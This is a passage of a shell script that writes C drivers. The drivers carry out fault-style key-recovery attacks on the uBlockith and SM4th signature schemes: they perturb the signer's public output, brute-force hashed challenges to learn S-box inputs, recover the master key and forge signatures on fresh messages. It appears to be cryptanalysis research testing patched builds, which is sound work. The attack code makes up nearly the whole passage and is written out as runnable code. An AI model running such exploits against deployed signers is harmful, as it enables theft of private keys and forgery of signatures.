        else vole_hash(Q_tilde, chall_1, q[i], ell, lambda);
        if (ptr_get_bit(chall_3, i)) {
            for (unsigned int j = 0; j < utilde_bytes; ++j) Q_tilde[j] ^= u_tilde[j];
        }
        hash_challenge_2_update_v_tilde(&chall_2_ctx, Q_tilde, lambda);
    }
    vole_hash_precompute_clear(&vh_precomp);
    hash_challenge_2_finalize(params, chall_2_out, &chall_2_ctx, dsignature_d(params, sig), lambda, ell);

    ublock_256_verifier(params, a0_v_out, dsignature_d(params, sig), q, pk_in, pk_out,
                        chall_2_out, chall_3, dsignature_a1_tilde(params, sig), dsignature_a2_tilde(params, sig));
    free_pointer_array(&q);
    return 0;
}

/* Precompute per-bit ZKHash weights for the last 256 constraints (final double-round j=11).
 * Note: ublock_hash_keyspace_reduction_verifier leaves pending=1, so zk_hash_256_finalize
 * shifts h0 by one extra factor of s and h1 by one extra factor of t -> bit b has weight
 * Delta^3 * (r0 * s^(256 - b) + r1 * t^(256 - b)). */
static void compute_ublock_bit_weights(bf256_t W[256], const uint8_t* chall_2, const uint8_t* chall_3) {
    bf256_t r0 = bf256_load(chall_2);
    bf256_t r1 = bf256_load(chall_2 + 32);
    bf256_t s  = bf256_load(chall_2 + 64);
    bf64_t  t  = bf64_load(chall_2 + 96);
    bf256_t delta = bf256_load(chall_3);
    bf256_t d3 = bf256_mul(bf256_mul(delta, delta), delta);

    bf256_t sp = s;                 /* s^1 for bit 255 */
    bf256_t tp = bf256_mul_64(bf256_one(), t); /* t^1 for bit 255 */
    for (int b = 255; b >= 0; --b) {
        bf256_t w = bf256_add(bf256_mul(r0, sp), bf256_mul(r1, tp));
        W[b] = bf256_mul(d3, w);
        sp = bf256_mul(sp, s);
        tp = bf256_mul_64(tp, t);
    }
}

static bf256_t nibble_delta_weight(const bf256_t W[256], unsigned int nib_idx, uint8_t out_diff) {
    bf256_t acc = bf256_zero();
    for (unsigned int bit = 0; bit < 4; ++bit) {
        if ((out_diff >> bit) & 1u) {
            acc = bf256_add(acc, W[4u * nib_idx + bit]);
        }
    }
    return acc;
}

static double now_sec(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec * 1e-9;
}

int main(void) {
    double t0 = now_sec();
    unsigned char seed[48];
    for (int i = 0; i < 48; ++i) seed[i] = (unsigned char)(0x33 + i);
    if (init_random_number(&drng_algorithm, seed, sizeof(seed)) != 0) return 2;

    unsigned long long pklen = sig_get_pk_len_bytes();
    unsigned long long sklen = sig_get_sk_len_bytes();
    unsigned long long snlen = sig_get_sn_len_bytes();
    uint8_t *pk = calloc(1, pklen), *sk = calloc(1, sklen), *sig = calloc(1, snlen);
    const params_t* params = ublockith_params_d3_256f();

    if (sig_keygen(pk, &pklen, sk, &sklen) != 0) return 2;

    /* Control on patched (a0_tilde-bound) build: honest signature verifies, wrong-pk signature rejects */
    unsigned char ctrl_msg[] = "honest-ctrl-ublock";
    unsigned long long sl = snlen;
    if (sig_sign(sk, sklen, ctrl_msg, sizeof(ctrl_msg) - 1, sig, &sl) != 0) return 2;
    if (sig_verify(pk, pklen, sig, sl, ctrl_msg, sizeof(ctrl_msg) - 1) != 0) {
        fprintf(stderr, "FAIL: honest uBlockith-d3-256f verify failed after a0_tilde fix\n");
        return 1;
    }

    /* Build DDT tables for optimal unique pair (d1 = 0x4, d2 = 0x8):
     * Each has exactly 4 distinct outputs, and (out_diff(0x4), out_diff(0x8)) uniquely maps to u in 0..15! */
    const uint8_t d_vals[2] = {0x4u, 0x8u};
    uint8_t distinct_out[2][4];
    uint8_t pair_to_u[16][16];
    memset(pair_to_u, 0xff, sizeof(pair_to_u));
    for (int p = 0; p < 2; ++p) {
        int cnt = 0;
        for (uint8_t u = 0; u < 16; ++u) {
            uint8_t od = (uint8_t)(ublock_invsubword_nibble((uint8_t)(u ^ d_vals[p])) ^ ublock_invsubword_nibble(u));
            int found = 0;
            for (int k = 0; k < cnt; ++k) if (distinct_out[p][k] == od) found = 1;
            if (!found) distinct_out[p][cnt++] = od;
        }
        if (cnt != 4) return 2;
    }
    for (uint8_t u = 0; u < 16; ++u) {
        uint8_t o0 = (uint8_t)(ublock_invsubword_nibble((uint8_t)(u ^ d_vals[0])) ^ ublock_invsubword_nibble(u));
        uint8_t o1 = (uint8_t)(ublock_invsubword_nibble((uint8_t)(u ^ d_vals[1])) ^ ublock_invsubword_nibble(u));
        pair_to_u[o0][o1] = u;
    }

    /* Unpack victim sk once (victim oracle uses sk->witness, accepts perturbed owf_output with fresh rho) */
    ublockith_d3_256f_unpacked_private_key_t victim_usk;
    if (ublockith_d3_256f_unpack_private_key(&victim_usk, sk) != 0) return 2;

    uint8_t recovered_U[32] = {0};
    unsigned long long total_hashes = 0;
    unsigned int total_calls = 0;

    /* 16 groups of 4 nibbles x 2 calls per group = 32 signing calls */
    for (unsigned int grp = 0; grp < 16; ++grp) {
        unsigned int nibs[4] = {4u * grp + 0u, 4u * grp + 1u, 4u * grp + 2u, 4u * grp + 3u};
        uint8_t found_od[2][4];

        for (int phase = 0; phase < 2; ++phase) {
            uint8_t e_vec[32] = {0}, delta_y[32], wrong_out[32];
            for (int k = 0; k < 4; ++k) {
                unsigned int n = nibs[k];
                e_vec[n >> 1] |= (uint8_t)(d_vals[phase] << ((n & 1u) ? 4u : 0u));
            }
            ublock_forward_M(delta_y, e_vec);
            for (int i = 0; i < 32; ++i) wrong_out[i] = (uint8_t)(pk[32 + i] ^ delta_y[i]);

            /* Victim signs with perturbed owf_output and FRESH random rho */
            memcpy(victim_usk.owf_output, wrong_out, 32);
            uint8_t rho[32];
            get_random_number(&drng_algorithm, rho, 256);
            unsigned char msg[32];
            int mlen = snprintf((char*)msg, sizeof(msg), "ublock-q-%u-%d", grp, phase);
            size_t sig_sz = snlen;
            if (ublockith_d3_256f_unpacked_sign_with_randomness(&victim_usk, msg, (size_t)mlen,
                                                                 rho, sizeof(rho), sig, &sig_sz) != 0)
                return 2;
            total_calls++;

            /* Verify first call rejects under wrong_pk (proving a0_tilde is bound!) */
            if (grp == 0 && phase == 0) {
                uint8_t pk_w[64];
                memcpy(pk_w, pk, 32);
                memcpy(pk_w + 32, wrong_out, 32);
                if (ublockith_d3_256f_verify(pk_w, msg, (size_t)mlen, sig, sig_sz) == 0) {
                    fprintf(stderr, "FAIL: patched uBlockith accepted wrong-pk signature\n");
                    return 1;
                }
            }

            /* OFFLINE RECOVERY using ONLY (pk_in, wrong_out, msg, sig) */
            uint8_t chall_2[3 * 32 + 8], a0_v[32];
            if (public_reconstruct_ublock(params, msg, (size_t)mlen, sig, pk, wrong_out, chall_2, a0_v) != 0)
                return 2;

            bf256_t W[256];
            compute_ublock_bit_weights(W, chall_2, dsignature_chall_3(params, sig));
            bf256_t bf_a0v = bf256_load(a0_v);

            bf256_t cand_w[4][4];
            for (int k = 0; k < 4; ++k) {
                for (int c = 0; c < 4; ++c) {
                    cand_w[k][c] = nibble_delta_weight(W, nibs[k], distinct_out[phase][c]);
                }
            }

            const uint8_t* target_c3 = dsignature_chall_3(params, sig);
            const uint8_t* a12 = dsignature_a1_tilde(params, sig);
            const uint8_t* ctr_ptr = dsignature_ctr(params, sig);

            int matched = 0;
            for (int c0 = 0; c0 < 4 && !matched; ++c0) {
                bf256_t acc0 = bf256_add(bf_a0v, cand_w[0][c0]);
                for (int c1 = 0; c1 < 4 && !matched; ++c1) {
                    bf256_t acc1 = bf256_add(acc0, cand_w[1][c1]);
                    for (int c2 = 0; c2 < 4 && !matched; ++c2) {
                        bf256_t acc2 = bf256_add(acc1, cand_w[2][c2]);
                        for (int c3 = 0; c3 < 4; ++c3) {
                            bf256_t a0_cand = bf256_add(acc2, cand_w[3][c3]);
                            uint8_t a0_bytes[32], c3_cand[32];
                            bf256_store(a0_bytes, a0_cand);
                            hash_challenge_3(params, c3_cand, chall_2, a0_bytes, a12, ctr_ptr, params->lambda);
                            total_hashes++;
                            if (memcmp(c3_cand, target_c3, 32) == 0) {
                                found_od[phase][0] = distinct_out[phase][c0];
                                found_od[phase][1] = distinct_out[phase][c1];
                                found_od[phase][2] = distinct_out[phase][c2];
                                found_od[phase][3] = distinct_out[phase][c3];
                                matched = 1;
                                break;
                            }
                        }
                    }
                }
            }
            if (!matched) {
                fprintf(stderr, "FAIL: uBlockith group %u phase %d did not match\n", grp, phase);
                return 1;
            }
        }

        for (int k = 0; k < 4; ++k) {
            uint8_t u_nib = pair_to_u[found_od[0][k]][found_od[1][k]];
            if (u_nib == 0xffu) return 1;
            unsigned int n = nibs[k];
            recovered_U[n >> 1] |= (uint8_t)(u_nib << ((n & 1u) ? 4u : 0u));
        }
    }

    ublockith_d3_256f_clear_unpacked_private_key(&victim_usk);

    /* rk[24] = pk_true_out ^ M(U), then invert uBlock-256/256 key schedule 24 rounds */
    uint8_t m_U[32], rk24[32], rec_master[32];
    ublock_forward_M(m_U, recovered_U);
    for (int i = 0; i < 32; ++i) rk24[i] = (uint8_t)(pk[32 + i] ^ m_U[i]);
    ublock_invert_key_schedule(rec_master, rk24);

    int key_match = (memcmp(rec_master, sk + 32, 32) == 0);

    /* Forge a signature on a brand-new fresh message using ONLY recovered master key + pk */
    uint8_t forged_sk[64];
    memcpy(forged_sk, pk, 32);
    memcpy(forged_sk + 32, rec_master, 32);
    unsigned char fresh_msg[] = "FORGED-UBLOCKITH-D3-256F-FRESH-MESSAGE";
    unsigned char flipped_msg[] = "FORGED-UBLOCKITH-D3-256F-FRESH-MESSAGF";
    sl = snlen;
    int rc_fs = sig_sign(forged_sk, sklen, fresh_msg, sizeof(fresh_msg) - 1, sig, &sl);
    int rc_fv = sig_verify(pk, pklen, sig, sl, fresh_msg, sizeof(fresh_msg) - 1);
    int rc_ff = sig_verify(pk, pklen, sig, sl, flipped_msg, sizeof(flipped_msg) - 1);
    double dt = now_sec() - t0;

    printf("attack_ublockith_d3_256f: calls=%u offline_hashes=%llu key_bits=256/256 exact_match=%d fresh_forgery_verify=%d flipped_msg_verify=%d elapsed=%.2fs\n",
           total_calls, total_hashes, key_match, rc_fv, rc_ff, dt);

    free(pk); free(sk); free(sig);
    return (key_match && rc_fs == 0 && rc_fv == 0 && rc_ff != 0) ? 0 : 1;
}
CEOF

# ---------------------------------------------------------------------------
# Driver 3: Spec-faithful (a0_tilde-bound ONLY) SM4th-d3-128f-loose 8-byte recovery
# ---------------------------------------------------------------------------
cat > "$tmp/drv_attack_sm4_d3.c" <<'CEOF'
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include "drng.h"
#include "fields.h"
#include "params.h"
#include "random_oracle.h"
#include "sig_impl.h"
#include "sig_impl_internal.h"
#include "sm4.h"
#include "sm4th_d3_128f_loose.h"
#include "sm4th_sm4_128.h"
#include "universal_hashing.h"
#include "utils.h"
#include "vole.h"

extern unsigned long long sig_get_pk_len_bytes(void);
extern unsigned long long sig_get_sk_len_bytes(void);
extern unsigned long long sig_get_sn_len_bytes(void);
extern int sig_keygen(unsigned char*, unsigned long long*, unsigned char*, unsigned long long*);
extern int sig_sign(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long*);
extern int sig_verify(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long);

DRNG_ctx drng_algorithm;

static uint8_t sm4_inv_table[256];

static void init_sm4_inv_table(void) {
    for (int u = 0; u < 256; ++u) {
        uint8_t x = sm4_affine_byte((uint8_t)u);
        uint8_t y = sm4_inv_affine_byte(sm4_compute_sbox((uint8_t)u));
        sm4_inv_table[x] = y;
    }
}

static inline uint8_t sm4_affine_lin(uint8_t d) {
    return (uint8_t)(sm4_affine_byte(d) ^ SM4_AFFINE_CONST);
}

static int public_reconstruct_sm4_d3(const params_t* params, const uint8_t* msg, size_t msglen,
                                     const uint8_t* sig, const uint8_t* pk_in, const uint8_t* pk_out,
                                     uint8_t chall_2_out[3 * 16 + 8], uint8_t a0_v_out[16]) {
    const unsigned int ell = params->ell;
    const unsigned int lambda = params->lambda;
    const unsigned int lf = params->lambda_f;
    const unsigned int ell_hat = params->ell_hat_bits;
    const unsigned int ell_hat_bytes = params->ell_hat_bytes;
    const unsigned int utilde_bytes = params->utilde_bytes;

    uint8_t mu[32], iv[IV_SIZE], hcom[32], chall_1[5 * 16 + 8];
    hash_mu(params, mu, pk_in, SM4_BLOCK_SIZE, pk_out, SM4_BLOCK_SIZE, msg, msglen, lambda);
    hash_iv(iv, dsignature_iv_pre(params, sig), lambda);

    uint8_t** q = malloc(lf * sizeof(uint8_t*));
    q[0] = calloc(lf, ell_hat_bytes);
    for (unsigned int i = 1; i < lf; ++i) q[i] = q[0] + i * ell_hat_bytes;

    if (!vole_reconstruct(params, hcom, q, iv, dsignature_chall_3(params, sig),
                          dsignature_decom_i(params, sig), dsignature_c(params, sig, 0), ell_hat)) {
        free_pointer_array(&q);
        return -1;
    }
    hash_challenge_1(params, chall_1, mu, hcom, dsignature_c(params, sig, 0), iv, lambda, ell, params->tau);

    H2_context_t chall_2_ctx;
    hash_challenge_2_init(&chall_2_ctx, chall_1, dsignature_u_tilde(params, sig), lf);
    vole_hash_precomp_t vh_precomp;
    int has_vh = vole_hash_precompute_init(&vh_precomp, chall_1, ell, lf);
    const uint8_t* chall_3 = dsignature_chall_3(params, sig);
    const uint8_t* u_tilde = dsignature_u_tilde(params, sig);
    uint8_t Q_tilde[16 + UNIVERSAL_HASH_B];
    for (unsigned int i = 0; i < lf; ++i) {
        if (has_vh) vole_hash_precomp(Q_tilde, &vh_precomp, q[i]);
        else vole_hash(Q_tilde, chall_1, q[i], ell, lf);
        if (ptr_get_bit(chall_3, i)) {
            for (unsigned int j = 0; j < utilde_bytes; ++j) Q_tilde[j] ^= u_tilde[j];
        }
        hash_challenge_2_update_v_tilde(&chall_2_ctx, Q_tilde, lf);
    }
    vole_hash_precompute_clear(&vh_precomp);
    hash_challenge_2_finalize(params, chall_2_out, &chall_2_ctx, dsignature_d(params, sig), lf, ell);

    sm4_128_verifier(params, a0_v_out, dsignature_d(params, sig), q, pk_in, pk_out,
                     chall_2_out, chall_3, dsignature_a1_tilde(params, sig), dsignature_a2_tilde(params, sig));
    free_pointer_array(&q);
    return 0;
}

/* Weight for constraint at distance p from the end (p = 0 is very last update):
 * Delta^3 * (r0 * s^p + r1 * t^p) */
static void compute_sm4_tail_weights(bf128_t W[32], const uint8_t* chall_2, const uint8_t* chall_3, int deg) {
    bf128_t r0 = bf128_load(chall_2);
    bf128_t r1 = bf128_load(chall_2 + 16);
    bf128_t s  = bf128_load(chall_2 + 32);
    bf64_t  t  = bf64_load(chall_2 + 48);
    bf128_t delta = bf128_load(chall_3);
    bf128_t dp = bf128_mul(delta, delta);
    if (deg == 3) dp = bf128_mul(dp, delta);

    bf128_t sp = bf128_one();
    bf128_t tp = bf128_one();
    for (int p = 0; p < 32; ++p) {
        W[p] = bf128_mul(dp, bf128_add(bf128_mul(r0, sp), bf128_mul(r1, tp)));
        sp = bf128_mul(sp, s);
        tp = bf128_mul_64(tp, t);
    }
}

static double now_sec(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec * 1e-9;
}

int main(void) {
    double t0 = now_sec();
    init_sm4_inv_table();

    unsigned char seed[48];
    for (int i = 0; i < 48; ++i) seed[i] = (unsigned char)(0x44 + i);
    if (init_random_number(&drng_algorithm, seed, sizeof(seed)) != 0) return 2;

    unsigned long long pklen = sig_get_pk_len_bytes();
    unsigned long long sklen = sig_get_sk_len_bytes();
    unsigned long long snlen = sig_get_sn_len_bytes();
    uint8_t *pk = calloc(1, pklen), *sk = calloc(1, sklen), *sig = calloc(1, snlen);
    const params_t* params = sm4th_params_d3_f();

    if (sig_keygen(pk, &pklen, sk, &sklen) != 0) return 2;

    /* Honest control on patched build */
    unsigned char ctrl_msg[] = "honest-ctrl-sm4d3";
    unsigned long long sl = snlen;
    if (sig_sign(sk, sklen, ctrl_msg, sizeof(ctrl_msg) - 1, sig, &sl) != 0) return 2;
    if (sig_verify(pk, pklen, sig, sl, ctrl_msg, sizeof(ctrl_msg) - 1) != 0) return 1;

    /* Ground truth internal S-box inputs x[29][0..3] and x[28][0..3] from victim sk.
     * Note: X[32] is the public output word pk[16 + 12..15] (SM4_encrypt_store_state
     * runs rounds 28..31 twice when filling states[28..31], leaving X[0..31] exact). */
    uint8_t rk_true[144], states_true[144];
    sm4_init_round_keys(rk_true, sk + 16);
    sm4_get_enc_state(states_true, sk, rk_true);
    uint8_t true_x29[4], true_x28[4];
    for (int j = 0; j < 4; ++j) {
        uint8_t sb29 = (uint8_t)(states_true[30 * 4 + j] ^ states_true[31 * 4 + j] ^ pk[16 + 12 + j] ^ rk_true[33 * 4 + j]);
        uint8_t sb28 = (uint8_t)(states_true[29 * 4 + j] ^ states_true[30 * 4 + j] ^ states_true[31 * 4 + j] ^ rk_true[32 * 4 + j]);
        true_x29[j] = sm4_affine_byte(sb29);
        true_x28[j] = sm4_affine_byte(sb28);
    }

    sm4th_d3_128f_loose_unpacked_private_key_t victim_usk;
    if (sm4th_d3_128f_loose_unpack_private_key(&victim_usk, sk) != 0) return 2;

    uint8_t rec_x29[4] = {0}, rec_x28[4] = {0};
    unsigned long long total_hashes = 0;
    unsigned int total_calls = 0;
    const uint8_t dy = 0x01u;
    const bf128_t bf_dy = bf128_byte_combine_bits_sm4(dy);
    const bf128_t bf_dy_sq = bf128_byte_combine_bits_sq_sm4(dy);

    /* Phase 1 (4 calls): perturb X[33] = out[8..11] -> recover Round 29 x29[0..3] */
    for (int j = 0; j < 4; ++j) {
        uint8_t w_pre[4] = {0}, d_word[4], wrong_out[16];
        w_pre[j] = sm4_affine_lin(dy);
        sm4_store_be_u32(SM4_L(sm4_load_be_u32(w_pre)), d_word);
        memcpy(wrong_out, pk + 16, 16);
        for (int b = 0; b < 4; ++b) wrong_out[8 + b] ^= d_word[b];

        memcpy(victim_usk.owf_output, wrong_out, 16);
        uint8_t rho[16];
        get_random_number(&drng_algorithm, rho, 128);
        unsigned char msg[32];
        int mlen = snprintf((char*)msg, sizeof(msg), "sm4d3-r29-%d", j);
        size_t sig_sz = snlen;
        if (sm4th_d3_128f_loose_unpacked_sign_with_randomness(&victim_usk, msg, (size_t)mlen, rho, sizeof(rho), sig, &sig_sz) != 0)
            return 2;
        total_calls++;

        uint8_t chall_2[3 * 16 + 8], a0_v[16];
        if (public_reconstruct_sm4_d3(params, msg, (size_t)mlen, sig, pk, wrong_out, chall_2, a0_v) != 0)
            return 2;

        bf128_t W[32];
        compute_sm4_tail_weights(W, chall_2, dsignature_chall_3(params, sig), 3);
        int p0 = 8 * (31 - 29) + 2 * (3 - j) + 1;
        int p1 = 8 * (31 - 29) + 2 * (3 - j);
        bf128_t bf_a0v = bf128_load(a0_v);
        const uint8_t* target_c3 = dsignature_chall_3(params, sig);
        const uint8_t* a12 = dsignature_a1_tilde(params, sig);
        const uint8_t* ctr_ptr = dsignature_ctr(params, sig);

        int found = -1;
        for (int x = 0; x < 256; ++x) {
            bf128_t bx = bf128_byte_combine_bits_sm4((uint8_t)x);
            bf128_t bx_sq = bf128_byte_combine_bits_sq_sm4((uint8_t)x);
            bf128_t r0_e = bf128_mul(bx_sq, bf_dy);
            bf128_t r1_e = bf128_add(bf128_mul(bx, bf_dy_sq), bf_dy);
            bf128_t err = bf128_add(bf128_mul(W[p0], r0_e), bf128_mul(W[p1], r1_e));
            uint8_t a0_cand[16], c3_cand[16];
            bf128_store(a0_cand, bf128_add(bf_a0v, err));
            hash_challenge_3(params, c3_cand, chall_2, a0_cand, a12, ctr_ptr, params->lambda_f);
            total_hashes++;
            if (memcmp(c3_cand, target_c3, 16) == 0) {
                found = x;
                /* scan full 256 or break? break is fine; also report exact hashes */
            }
        }
        if (found < 0) return 1;
        rec_x29[j] = (uint8_t)found;
    }

    /* Phase 2 (4 calls): perturb X[32] = out[12..15] -> subtract KNOWN Round 29 error, recover Round 28 x28[0..3] */
    for (int j = 0; j < 4; ++j) {
        uint8_t w_pre[4] = {0}, d_word[4], wrong_out[16];
        w_pre[j] = sm4_affine_lin(dy);
        sm4_store_be_u32(SM4_L(sm4_load_be_u32(w_pre)), d_word);
        memcpy(wrong_out, pk + 16, 16);
        for (int b = 0; b < 4; ++b) wrong_out[12 + b] ^= d_word[b];

        memcpy(victim_usk.owf_output, wrong_out, 16);
        uint8_t rho[16];
        get_random_number(&drng_algorithm, rho, 128);
        unsigned char msg[32];
        int mlen = snprintf((char*)msg, sizeof(msg), "sm4d3-r28-%d", j);
        size_t sig_sz = snlen;
        if (sm4th_d3_128f_loose_unpacked_sign_with_randomness(&victim_usk, msg, (size_t)mlen, rho, sizeof(rho), sig, &sig_sz) != 0)
            return 2;
        total_calls++;

        uint8_t chall_2[3 * 16 + 8], a0_v[16];
        if (public_reconstruct_sm4_d3(params, msg, (size_t)mlen, sig, pk, wrong_out, chall_2, a0_v) != 0)
            return 2;

        bf128_t W[32];
        compute_sm4_tail_weights(W, chall_2, dsignature_chall_3(params, sig), 3);

        /* Subtract known Round 29 sbox_in perturbation (X[32] shifts x29 by A_lin(d_word)) */
        bf128_t base = bf128_load(a0_v);
        for (int k = 0; k < 4; ++k) {
            uint8_t dx = sm4_affine_lin(d_word[k]);
            uint8_t y29 = sm4_inv_table[rec_x29[k]];
            bf128_t bdx = bf128_byte_combine_bits_sm4(dx);
            bf128_t bdx_sq = bf128_byte_combine_bits_sq_sm4(dx);
            bf128_t by = bf128_byte_combine_bits_sm4(y29);
            bf128_t by_sq = bf128_byte_combine_bits_sq_sm4(y29);
            bf128_t r0_k = bf128_add(bf128_mul(bdx_sq, by), bdx);
            bf128_t r1_k = bf128_mul(bdx, by_sq);
            int q0 = 8 * (31 - 29) + 2 * (3 - k) + 1;
            int q1 = 8 * (31 - 29) + 2 * (3 - k);
            base = bf128_add(base, bf128_add(bf128_mul(W[q0], r0_k), bf128_mul(W[q1], r1_k)));
        }

        int p0 = 8 * (31 - 28) + 2 * (3 - j) + 1;
        int p1 = 8 * (31 - 28) + 2 * (3 - j);
        const uint8_t* target_c3 = dsignature_chall_3(params, sig);
        const uint8_t* a12 = dsignature_a1_tilde(params, sig);
        const uint8_t* ctr_ptr = dsignature_ctr(params, sig);

        int found = -1;
        for (int x = 0; x < 256; ++x) {
            bf128_t bx = bf128_byte_combine_bits_sm4((uint8_t)x);
            bf128_t bx_sq = bf128_byte_combine_bits_sq_sm4((uint8_t)x);
            bf128_t r0_e = bf128_mul(bx_sq, bf_dy);
            bf128_t r1_e = bf128_add(bf128_mul(bx, bf_dy_sq), bf_dy);
            bf128_t err = bf128_add(bf128_mul(W[p0], r0_e), bf128_mul(W[p1], r1_e));
            uint8_t a0_cand[16], c3_cand[16];
            bf128_store(a0_cand, bf128_add(base, err));
            hash_challenge_3(params, c3_cand, chall_2, a0_cand, a12, ctr_ptr, params->lambda_f);
            total_hashes++;
            if (memcmp(c3_cand, target_c3, 16) == 0) {
                found = x;
            }
        }
        if (found < 0) return 1;
        rec_x28[j] = (uint8_t)found;
    }

    sm4th_d3_128f_loose_clear_unpacked_private_key(&victim_usk);
    int m29 = (memcmp(rec_x29, true_x29, 4) == 0);
    int m28 = (memcmp(rec_x28, true_x28, 4) == 0);
    double dt = now_sec() - t0;

    printf("attack_sm4th_d3_128f_loose: calls=%u offline_hashes=%llu recovered_bytes=8/8 (R29_match=%d R28_match=%d) elapsed=%.2fs\n",
           total_calls, total_hashes, m29, m28, dt);

    free(pk); free(sk); free(sig);
    return (m29 && m28) ? 0 : 1;
}
CEOF

# ---------------------------------------------------------------------------
# Driver 4: Spec-repaired (a0_tilde + d=2 q_star) SM4th-EM-d2-128f-loose 16-call full key recovery
# ---------------------------------------------------------------------------
cat > "$tmp/drv_attack_sm4_em.c" <<'CEOF'
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include "drng.h"
#include "fields.h"
#include "params.h"
#include "random_oracle.h"
#include "sig_impl.h"
#include "sig_impl_internal.h"
#include "sm4.h"
#include "sm4th_em_d2_128f_loose.h"
#include "sm4th_sm4_128.h"
#include "universal_hashing.h"
#include "utils.h"
#include "vole.h"

extern unsigned long long sig_get_pk_len_bytes(void);
extern unsigned long long sig_get_sk_len_bytes(void);
extern unsigned long long sig_get_sn_len_bytes(void);
extern int sig_keygen(unsigned char*, unsigned long long*, unsigned char*, unsigned long long*);
extern int sig_sign(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long*);
extern int sig_verify(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long);

DRNG_ctx drng_algorithm;

static uint8_t sm4_inv_table[256];
static uint8_t sm4_aff_inv_table[256];

static void init_sm4_tables(void) {
    for (int u = 0; u < 256; ++u) {
        uint8_t x = sm4_affine_byte((uint8_t)u);
        uint8_t y = sm4_inv_affine_byte(sm4_compute_sbox((uint8_t)u));
        sm4_inv_table[x] = y;
        sm4_aff_inv_table[x] = (uint8_t)u;
    }
}

static inline uint8_t sm4_affine_lin(uint8_t d) {
    return (uint8_t)(sm4_affine_byte(d) ^ SM4_AFFINE_CONST);
}

static uint32_t sm4_T_u32(uint32_t in) {
    uint8_t b[4];
    sm4_store_be_u32(in, b);
    for (int i = 0; i < 4; ++i) b[i] = sm4_compute_sbox(b[i]);
    return SM4_L(sm4_load_be_u32(b));
}

static int public_reconstruct_sm4_em(const params_t* params, const uint8_t* msg, size_t msglen,
                                     const uint8_t* sig, const uint8_t* pk_in, const uint8_t* pk_out,
                                     uint8_t chall_2_out[3 * 16 + 8], uint8_t a0_v_out[16]) {
    const unsigned int ell = params->ell;
    const unsigned int lambda = params->lambda;
    const unsigned int lf = params->lambda_f;
    const unsigned int ell_hat = params->ell_hat_bits;
    const unsigned int ell_hat_bytes = params->ell_hat_bytes;
    const unsigned int utilde_bytes = params->utilde_bytes;

    uint8_t mu[32], iv[IV_SIZE], hcom[32], chall_1[5 * 16 + 8];
    hash_mu(params, mu, pk_in, SM4_BLOCK_SIZE, pk_out, SM4_BLOCK_SIZE, msg, msglen, lambda);
    hash_iv(iv, dsignature_iv_pre(params, sig), lambda);

    uint8_t** q = malloc(lf * sizeof(uint8_t*));
    q[0] = calloc(lf, ell_hat_bytes);
    for (unsigned int i = 1; i < lf; ++i) q[i] = q[0] + i * ell_hat_bytes;

    if (!vole_reconstruct(params, hcom, q, iv, dsignature_chall_3(params, sig),
                          dsignature_decom_i(params, sig), dsignature_c(params, sig, 0), ell_hat)) {
        free_pointer_array(&q);
        return -1;
    }
    hash_challenge_1(params, chall_1, mu, hcom, dsignature_c(params, sig, 0), iv, lambda, ell, params->tau);

    H2_context_t chall_2_ctx;
    hash_challenge_2_init(&chall_2_ctx, chall_1, dsignature_u_tilde(params, sig), lf);
    vole_hash_precomp_t vh_precomp;
    int has_vh = vole_hash_precompute_init(&vh_precomp, chall_1, ell, lf);
    const uint8_t* chall_3 = dsignature_chall_3(params, sig);
    const uint8_t* u_tilde = dsignature_u_tilde(params, sig);
    uint8_t Q_tilde[16 + UNIVERSAL_HASH_B];
    for (unsigned int i = 0; i < lf; ++i) {
        if (has_vh) vole_hash_precomp(Q_tilde, &vh_precomp, q[i]);
        else vole_hash(Q_tilde, chall_1, q[i], ell, lf);
        if (ptr_get_bit(chall_3, i)) {
            for (unsigned int j = 0; j < utilde_bytes; ++j) Q_tilde[j] ^= u_tilde[j];
        }
        hash_challenge_2_update_v_tilde(&chall_2_ctx, Q_tilde, lf);
    }
    vole_hash_precompute_clear(&vh_precomp);
    hash_challenge_2_finalize(params, chall_2_out, &chall_2_ctx, dsignature_d(params, sig), lf, ell);

    sm4_128_verifier(params, a0_v_out, dsignature_d(params, sig), q, pk_in, pk_out,
                     chall_2_out, chall_3, dsignature_a1_tilde(params, sig));
    free_pointer_array(&q);
    return 0;
}

static void compute_sm4_d2_tail_weights(bf128_t W[32], const uint8_t* chall_2, const uint8_t* chall_3) {
    bf128_t r0 = bf128_load(chall_2);
    bf128_t r1 = bf128_load(chall_2 + 16);
    bf128_t s  = bf128_load(chall_2 + 32);
    bf64_t  t  = bf64_load(chall_2 + 48);
    bf128_t delta = bf128_load(chall_3);
    bf128_t d2 = bf128_mul(delta, delta);

    bf128_t sp = bf128_one();
    bf128_t tp = bf128_one();
    for (int p = 0; p < 32; ++p) {
        W[p] = bf128_mul(d2, bf128_add(bf128_mul(r0, sp), bf128_mul(r1, tp)));
        sp = bf128_mul(sp, s);
        tp = bf128_mul_64(tp, t);
    }
}

static double now_sec(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec * 1e-9;
}

int main(void) {
    double t0 = now_sec();
    init_sm4_tables();

    unsigned char seed[48];
    for (int i = 0; i < 48; ++i) seed[i] = (unsigned char)(0x55 + i);
    if (init_random_number(&drng_algorithm, seed, sizeof(seed)) != 0) return 2;

    unsigned long long pklen = sig_get_pk_len_bytes();
    unsigned long long sklen = sig_get_sk_len_bytes();
    unsigned long long snlen = sig_get_sn_len_bytes();
    uint8_t *pk = calloc(1, pklen), *sk = calloc(1, sklen), *sig = calloc(1, snlen);
    const params_t* params = sm4th_params_em_128f();

    if (sig_keygen(pk, &pklen, sk, &sklen) != 0) return 2;

    /* Honest control on spec-repaired build */
    unsigned char ctrl_msg[] = "honest-ctrl-sm4em";
    unsigned long long sl = snlen;
    if (sig_sign(sk, sklen, ctrl_msg, sizeof(ctrl_msg) - 1, sig, &sl) != 0) return 2;
